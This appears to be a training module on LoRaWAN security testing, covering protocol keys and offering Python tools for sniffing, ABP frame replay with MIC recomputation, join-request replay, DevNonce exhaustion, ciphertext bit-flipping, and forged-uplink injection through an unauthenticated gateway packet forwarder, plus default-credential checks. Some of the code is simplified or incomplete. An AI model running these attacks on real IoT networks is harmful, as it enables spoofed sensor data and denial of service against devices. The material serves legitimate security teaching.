# LoRaWAN Security Testing

## Learning Objectives
- Understand LoRaWAN architecture, classes, and security mechanisms
- Set up LoRa/LoRaWAN sniffing and analysis environment
- Exploit LoRaWAN key management and session vulnerabilities
- Perform replay, bit-flipping, and jamming attacks
- Test LoRaWAN gateways and network server security

## 1. LoRaWAN Architecture

### 1.1 LoRaWAN Network Structure
```
LoRaWAN Network Architecture:
┌──────────┐    LoRa RF    ┌──────────┐   IP/Backhaul  ┌──────────────┐
│End Device│───────────────>│ Gateway  │───────────────>│Network Server│
│(Sensor)  │<───────────────│          │<───────────────│              │
└──────────┘                └──────────┘                └──────┬───────┘
                                                               │
┌──────────┐    LoRa RF    ┌──────────┐                ┌──────┴───────┐
│End Device│───────────────>│ Gateway  │───────────────>│ Application  │
│(Actuator)│<───────────────│          │                │   Server     │
└──────────┘                └──────────┘                └──────────────┘

Device Classes:
- Class A: Bi-directional, lowest power (most IoT sensors)
  - TX then 2 short RX windows
- Class B: Scheduled RX slots (beacons)
- Class C: Continuous RX (actuators, always listening)

LoRaWAN Versions:
- v1.0.x: Original, known vulnerabilities
- v1.1: Improved key management, roaming support
```

### 1.2 LoRaWAN Security Keys
```
LoRaWAN v1.0 Keys:
┌─────────────────────────────────────────────────┐
│ AppKey (Root Key)                                │
│ - 128-bit AES key, pre-provisioned              │
│ - Used during OTAA join to derive session keys   │
│                                                  │
│ NwkSKey (Network Session Key)                    │
│ - Derived from AppKey during join                │
│ - Used for MIC (Message Integrity Code)          │
│ - Encrypts MAC commands (FOpts)                  │
│                                                  │
│ AppSKey (Application Session Key)                │
│ - Derived from AppKey during join                │
│ - Encrypts application payload (FRMPayload)      │
│ - End-to-end: Network Server cannot read payload │
│                                                  │
│ DevAddr: 32-bit device address                   │
│ DevNonce: Counter to prevent replay of joins     │
└─────────────────────────────────────────────────┘

Activation Methods:
- OTAA (Over-The-Air Activation): Secure join procedure
- ABP (Activation By Personalization): Static keys (less secure)
  - No join procedure, keys are hardcoded
  - Frame counters reset on reboot = replay vulnerability
```

## 2. LoRaWAN Sniffing Setup

### 2.1 Hardware Options
```bash
# Option 1: SDR-based (HackRF One, RTL-SDR, USRP)
# Most flexible, can capture any LoRa configuration

# Option 2: LoRa development boards
# RAK831/RAK2245 gateway concentrator
# SX1276/SX1278 modules (Arduino/ESP32)
# Heltec WiFi LoRa 32

# Option 3: Dedicated LoRa sniffers
# LoStik USB LoRa dongle

# SDR Setup with gr-lora
sudo apt install gnuradio
git clone https://github.com/rpp0/gr-lora.git
cd gr-lora
mkdir build && cd build
cmake ..
make -j$(nproc)
sudo make install
sudo ldconfig
```

### 2.2 LoRaWAN Traffic Capture
```python
#!/usr/bin/env python3
"""LoRaWAN packet capture and decoder"""

# Using LoRa radio module directly
from SX127x.LoRa import *
from SX127x.board_config import BOARD
import struct
import json

class LoRaWANSniffer(LoRa):
    def __init__(self):
        BOARD.setup()
        super().__init__(verbose=False)
        self.set_mode(MODE.SLEEP)
        self.set_dio_mapping([0]*6)
        self.packets = []

    def configure(self, freq=868.1, bw=BW.BW125, sf=7, cr=CODING_RATE.CR4_5):
        """Configure radio for LoRaWAN sniffing"""
        self.set_freq(freq)
        self.set_bw(bw)
        self.set_spreading_factor(sf)
        self.set_coding_rate(cr)
        self.set_preamble(8)
        self.set_sync_word(0x34)  # LoRaWAN sync word
        self.set_rx_crc(True)
        print(f"[*] Configured: {freq}MHz, SF{sf}, BW{bw}")

    def on_rx_done(self):
        """Called when a packet is received"""
        payload = self.read_payload(nocheck=True)
        rssi = self.get_pkt_rssi_value()
        snr = self.get_pkt_snr_value()

        packet = bytes(payload)
        decoded = self.decode_lorawan(packet)

        print(f"\n[RX] RSSI:{rssi} SNR:{snr}")
        print(f"  Raw: {packet.hex()}")
        if decoded:
            print(f"  Decoded: {json.dumps(decoded, indent=2)}")

        self.packets.append({
            "raw": packet.hex(),
            "rssi": rssi,
            "snr": snr,
            "decoded": decoded
        })

        self.reset_ptr_rx()
        self.set_mode(MODE.RXCONT)

    def decode_lorawan(self, data):
        """Decode LoRaWAN MAC header"""
        if len(data) < 12:
            return None

        mhdr = data[0]
        mtype = (mhdr >> 5) & 0x07
        major = mhdr & 0x03

        mtypes = {
            0: "Join Request",
            1: "Join Accept",
            2: "Unconfirmed Data Up",
            3: "Unconfirmed Data Down",
            4: "Confirmed Data Up",
            5: "Confirmed Data Down",
            6: "Rejoin Request",
            7: "Proprietary"
        }

        result = {
            "mtype": mtypes.get(mtype, f"Unknown({mtype})"),
            "major": major
        }

        if mtype == 0:  # Join Request
            appeui = data[1:9][::-1].hex()
            deveui = data[9:17][::-1].hex()
            devnonce = struct.unpack("<H", data[17:19])[0]
            result.update({
                "appeui": appeui,
                "deveui": deveui,
                "devnonce": devnonce
            })

        elif mtype in [2, 3, 4, 5]:  # Data frames
            devaddr = struct.unpack("<I", data[1:5])[0]
            fctrl = data[5]
            fcnt = struct.unpack("<H", data[6:8])[0]
            result.update({
                "devaddr": f"0x{devaddr:08x}",
                "fctrl": f"0x{fctrl:02x}",
                "fcnt": fcnt,
                "adr": bool(fctrl & 0x80),
                "ack": bool(fctrl & 0x20),
                "fpending": bool(fctrl & 0x10),
                "foptslen": fctrl & 0x0f
            })

        return result

    def start_sniffing(self):
        """Start continuous RX"""
        self.set_mode(MODE.RXCONT)
        print("[*] LoRaWAN sniffer started...")
        while True:
            pass

# Usage
sniffer = LoRaWANSniffer()
sniffer.configure(freq=868.1, sf=7)
sniffer.start_sniffing()
```

## 3. LoRaWAN Attacks

### 3.1 ABP Replay Attack
```python
#!/usr/bin/env python3
"""Replay attack against ABP-activated LoRaWAN devices"""

# ABP devices that reset frame counters on reboot are vulnerable
# If we capture a valid uplink, we can replay it after device reboots

import struct
from Crypto.Cipher import AES
from Crypto.Hash import CMAC

class LoRaWANReplay:
    def __init__(self, devaddr, nwkskey=None, appskey=None):
        self.devaddr = devaddr
        self.nwkskey = nwkskey  # bytes
        self.appskey = appskey  # bytes

    def compute_mic(self, mhdr, fhdr, fport, frmpayload, fcnt, direction=0):
        """Compute LoRaWAN MIC"""
        # B0 block
        b0 = struct.pack("<BBIHBI",
            0x49,           # Fixed
            0, 0, 0, 0,    # Padding (simplified)
            direction,      # 0=uplink, 1=downlink
            self.devaddr
        )
        b0 += struct.pack("<IB", fcnt, 0)  # FCnt + padding
        msg = bytes([mhdr]) + fhdr
        if fport is not None:
            msg += bytes([fport]) + frmpayload
        b0 += struct.pack("B", len(msg))

        cobj = CMAC.new(self.nwkskey, ciphermod=AES)
        cobj.update(b0 + msg)
        return cobj.digest()[:4]

    def craft_replay(self, captured_packet, new_fcnt=0):
        """Modify frame counter in captured packet for replay"""
        # Parse original packet
        mhdr = captured_packet[0]
        devaddr = struct.unpack("<I", captured_packet[1:5])[0]
        fctrl = captured_packet[5]
        foptslen = fctrl & 0x0f

        # Replace frame counter
        new_packet = bytearray(captured_packet)
        new_packet[6:8] = struct.pack("<H", new_fcnt)

        # Recalculate MIC if we have the key
        if self.nwkskey:
            fhdr = new_packet[1:8+foptslen]
            payload_start = 8 + foptslen
            fport = new_packet[payload_start] if payload_start < len(new_packet)-4 else None
            frmpayload = new_packet[payload_start+1:-4] if fport else b''
            mic = self.compute_mic(mhdr, fhdr, fport, frmpayload, new_fcnt)
            new_packet[-4:] = mic

        return bytes(new_packet)

# After capturing a valid frame and extracting keys from firmware:
replayer = LoRaWANReplay(
    devaddr=0x26011234,
    nwkskey=bytes.fromhex("00112233445566778899AABBCCDDEEFF"),
    appskey=bytes.fromhex("FFEEDDCCBBAA99887766554433221100")
)
```

### 3.2 Join Request Replay / DevNonce Attack
```python
#!/usr/bin/env python3
"""Attack LoRaWAN join procedure"""

class JoinAttacker:
    """
    LoRaWAN v1.0 vulnerability:
    - DevNonce is a random 16-bit value
    - Only 65536 possible values
    - If server doesn't track used nonces: replay join requests
    - Can cause denial of service by exhausting nonces
    """

    def __init__(self):
        self.captured_joins = []

    def replay_join_request(self, captured_join):
        """
        Replay a captured Join Request.
        If the network server accepts it:
        - New session keys are generated
        - Original device is disconnected
        - Denial of service achieved
        """
        # The Join Request contains:
        # AppEUI (8 bytes) + DevEUI (8 bytes) + DevNonce (2 bytes) + MIC (4 bytes)
        # Replay the exact same frame
        return captured_join  # Replay as-is

    def devnonce_exhaustion(self, appeui, deveui):
        """
        Send Join Requests with all possible DevNonce values.
        After 65536 attempts, the device can never join again
        (if server properly tracks nonces).
        """
        frames = []
        for nonce in range(65536):
            # Would need AppKey to compute valid MIC
            # But some servers don't validate MIC on join requests
            print(f"[*] Testing DevNonce: {nonce}")
        return frames

attacker = JoinAttacker()
```

### 3.3 Bit-Flipping Attack
```python
#!/usr/bin/env python3
"""
LoRaWAN v1.0 bit-flipping attack.
LoRaWAN uses AES-CTR for payload encryption.
CTR mode is malleable - flipping a ciphertext bit flips the plaintext bit.
MIC only covers the frame header, not the encrypted payload in some implementations.
"""

def bit_flip_payload(encrypted_payload, position, xor_byte):
    """
    Flip specific bits in encrypted LoRaWAN payload.
    If we know the plaintext structure, we can modify values
    without knowing the encryption key.

    Example: Sensor reports temperature as 2-byte integer
    If current reading is 0x0019 (25°C), XOR with 0x00FF
    to change it to 0x00E6 (230°C) - triggering false alarm
    """
    modified = bytearray(encrypted_payload)
    modified[position] ^= xor_byte
    return bytes(modified)

# Example: Modify a sensor reading
# Assuming payload structure: [sensor_type(1), value(2), battery(1)]
original_encrypted = bytes.fromhex("a1b2c3d4")
# Flip bits in the value field (bytes 1-2)
modified = bit_flip_payload(original_encrypted, 1, 0xFF)
print(f"Original: {original_encrypted.hex()}")
print(f"Modified: {modified.hex()}")
```

### 3.4 Gateway Attacks
```bash
# LoRaWAN gateways often have weak security

# Scan for gateway management interfaces
nmap -sV -p 80,443,1700,8080 <gateway_ip>

# Port 1700: Semtech UDP Packet Forwarder (common)
# No authentication by default!

# Inject forged uplink via packet forwarder protocol
python3 -c "
import socket
import json
import base64
import struct

# Semtech packet forwarder PUSH_DATA
gateway_eui = bytes.fromhex('AA555A0000000000')
fake_uplink = base64.b64encode(b'\x40\x34\x12\x01\x26\x80\x00\x00\x01\xde\xad\xbe\xef').decode()

push_data = {
    'rxpk': [{
        'time': '2024-01-01T00:00:00Z',
        'tmst': 0,
        'chan': 0,
        'rfch': 0,
        'freq': 868.1,
        'stat': 1,
        'modu': 'LORA',
        'datr': 'SF7BW125',
        'codr': '4/5',
        'lsnr': 10.0,
        'rssi': -50,
        'size': len(base64.b64decode(fake_uplink)),
        'data': fake_uplink
    }]
}

# Protocol: version(1) + token(2) + identifier(1) + gateway_eui(8) + json
header = struct.pack('>BHB', 2, 0x1234, 0) + gateway_eui
payload = header + json.dumps(push_data).encode()

sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
sock.sendto(payload, ('<network_server_ip>', 1700))
print('[*] Forged uplink injected via gateway')
"

# Check for default gateway credentials
# Common defaults: admin/admin, root/root, admin/password
curl -u admin:admin http://<gateway_ip>/api/status
```

## 4. LoRaWAN Pentesting Methodology

### 4.1 Assessment Checklist
```
LoRaWAN Security Assessment:

1. [ ] Identify activation method (OTAA vs ABP)
   - ABP = higher risk (static keys, counter issues)
2. [ ] Check LoRaWAN version (v1.0 vs v1.1)
   - v1.0 = more attack surface
3. [ ] Capture Join procedure (OTAA)
   - Check if DevNonce is properly validated
4. [ ] Analyze frame counters
   - Do they reset on reboot? (replay vulnerability)
   - Are gaps handled properly?
5. [ ] Test payload encryption
   - Is FPort 0 used? (MAC commands in payload)
   - Is application payload actually encrypted?
6. [ ] Check gateway security
   - Default credentials
   - Exposed management interfaces
   - Packet forwarder authentication
7. [ ] Test network server
   - API security
   - Device provisioning security
   - Key management
8. [ ] Physical device analysis
   - Extract keys from firmware/flash
   - Debug interfaces (UART/JTAG)
```

## 5. Hands-On Lab: LoRaWAN Attack Simulation

### Lab Setup
```bash
# Using ChirpStack as LoRaWAN network server
docker-compose -f chirpstack-docker/docker-compose.yml up -d

# Configure a test device (ABP mode for vulnerability testing)
# Access ChirpStack web UI at http://localhost:8080

# Use LoRa radio module for packet injection
# OR use the ChirpStack API to simulate traffic

# Required hardware:
# - LoRa development board (Heltec, TTGO, RAK)
# - Optional: HackRF for SDR-based sniffing
```

## Summary
- LoRaWAN security heavily depends on proper key management and version
- ABP activation is inherently less secure (static keys, counter resets)
- Frame counter manipulation enables replay attacks
- CTR mode encryption allows bit-flipping without knowing keys
- Gateways often lack authentication on packet forwarder protocol
- LoRaWAN v1.1 addresses many v1.0 vulnerabilities but adoption is slow
- Physical key extraction from devices is often the easiest attack vector

---
*Next: [SDR Analysis](sdr-analysis.md)*
